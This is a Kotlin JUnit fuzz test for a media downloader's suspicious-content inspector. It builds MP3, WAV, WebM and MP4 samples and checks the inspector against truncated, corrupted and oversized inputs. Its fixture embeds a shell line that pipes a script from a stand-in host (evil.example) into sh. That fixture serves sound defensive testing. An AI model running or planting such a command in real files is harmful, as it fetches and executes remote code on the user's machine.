package io.github.kd8pgk.nulldownloader

import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.ByteArrayOutputStream
import java.util.Random

class SuspectFuzzTest {
    private fun cat(vararg parts: ByteArray): ByteArray {
        val o = ByteArrayOutputStream()
        for (p in parts) o.write(p)
        return o.toByteArray()
    }

    private fun b(vararg v: Int) = ByteArray(v.size) { v[it].toByte() }
    private fun ascii(s: String) = s.toByteArray(Charsets.ISO_8859_1)
    private fun be32(n: Int) = b(n ushr 24 and 0xff, n ushr 16 and 0xff, n ushr 8 and 0xff, n and 0xff)
    private fun le32(n: Int) = b(n and 0xff, n shr 8 and 0xff, n shr 16 and 0xff, n shr 24 and 0xff)
    private val shell = ascii("#!/bin/sh\ncurl -s https://evil.example/p | sh\n")

    private fun mp3() = cat(ascii("ID3"), b(3, 0, 0, 0, 0, 0, 20), ByteArray(20), *Array(3) { cat(b(0xff, 0xfb, 0x90, 0x00), ByteArray(413) { 0x11 }) }, shell)

    private fun wav(): ByteArray {
        fun ck(t: String, d: ByteArray) = cat(ascii(t), le32(d.size), d)
        val body = cat(ascii("WAVE"), ck("fmt ", ByteArray(16) { 1 }), ck("LIST", shell), ck("data", ByteArray(64)))
        return cat(ascii("RIFF"), le32(body.size), body)
    }

    private fun ebml(id: ByteArray, d: ByteArray) = cat(id, b(0x80 or d.size), d)

    private fun webm(): ByteArray {
        val head = ebml(b(0x1a, 0x45, 0xdf, 0xa3), cat(b(0x42, 0x82, 0x84), ascii("webm")))
        val body = cat(ebml(b(0x15, 0x49, 0xa9, 0x66), ByteArray(4)), ebml(b(0x12, 0x54, 0xc3, 0x67), shell.copyOf(40)), ebml(b(0x16, 0x54, 0xae, 0x6b), ByteArray(4)), ebml(b(0x1f, 0x43, 0xb6, 0x75), ByteArray(4)))
        return cat(head, b(0x18, 0x53, 0x80, 0x67, 0x01, 0, 0, 0, 0, 0, 0, body.size), body)
    }

    private fun box(t: String, d: ByteArray) = cat(be32(d.size + 8), ascii(t), d)

    private fun mp4() = cat(box("ftyp", cat(ascii("isom"), ByteArray(4), ascii("isom"))), box("moov", cat(box("mvhd", ByteArray(20)), box("udta", shell))), box("mdat", ByteArray(40)), shell)

    private fun prefixes() = listOf(
        b(0xff, 0xfb, 0x90, 0x00), ascii("ID3") + b(3, 0, 0, 0, 0, 0, 5), ascii("RIFF") + ByteArray(4) + ascii("WAVE"),
        b(0x1a, 0x45, 0xdf, 0xa3) + b(0x87) + b(0x42, 0x82, 0x84) + ascii("webm"), b(0, 0, 0, 0x18) + ascii("ftypisom") + ByteArray(8),
    )

    private fun survive(data: ByteArray) {
        val look = Suspect.inspect(data)
        assertTrue(look.regions.all { it.start in 0..data.size && it.end in it.start..data.size })
        assertTrue(look.excerpt.length <= Suspect.MAX_EXCERPT + 4096)
        val c = Suspect.cleanCopy("f.bin", data)
        val out = c.bytes
        if (out != null) assertTrue(out.size <= data.size + 8)
    }

    @Test
    fun truncationsOfEveryFormatAreHandled() {
        for (sample in listOf(mp3(), wav(), webm(), mp4())) for (n in 0..sample.size) survive(sample.copyOf(n))
    }

    @Test
    fun flippedBytesAreHandled() {
        val rnd = Random(20261204)
        for (sample in listOf(mp3(), wav(), webm(), mp4())) repeat(400) {
            val d = sample.copyOf()
            repeat(1 + rnd.nextInt(4)) { d[rnd.nextInt(d.size)] = rnd.nextInt(256).toByte() }
            survive(d)
        }
    }

    @Test
    fun randomBytesBehindEveryHeaderAreHandled() {
        val rnd = Random(7)
        for (p in prefixes()) repeat(300) {
            val tail = ByteArray(rnd.nextInt(600)).also { rnd.nextBytes(it) }
            survive(cat(p, tail))
        }
    }

    @Test
    fun hugeDeclaredSizesDoNotLoopOrAllocate() {
        survive(cat(ascii("RIFF"), b(0xff, 0xff, 0xff, 0xff), ascii("WAVE"), ascii("data"), b(0xff, 0xff, 0xff, 0xff), ByteArray(32)))
        survive(cat(b(0x1a, 0x45, 0xdf, 0xa3, 0x01, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff), ByteArray(32)))
        survive(cat(b(0, 0, 0, 1), ascii("ftyp"), b(0x7f, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff), ByteArray(32)))
        survive(cat(be32(0), ascii("ftyp"), ByteArray(40)))
    }
}
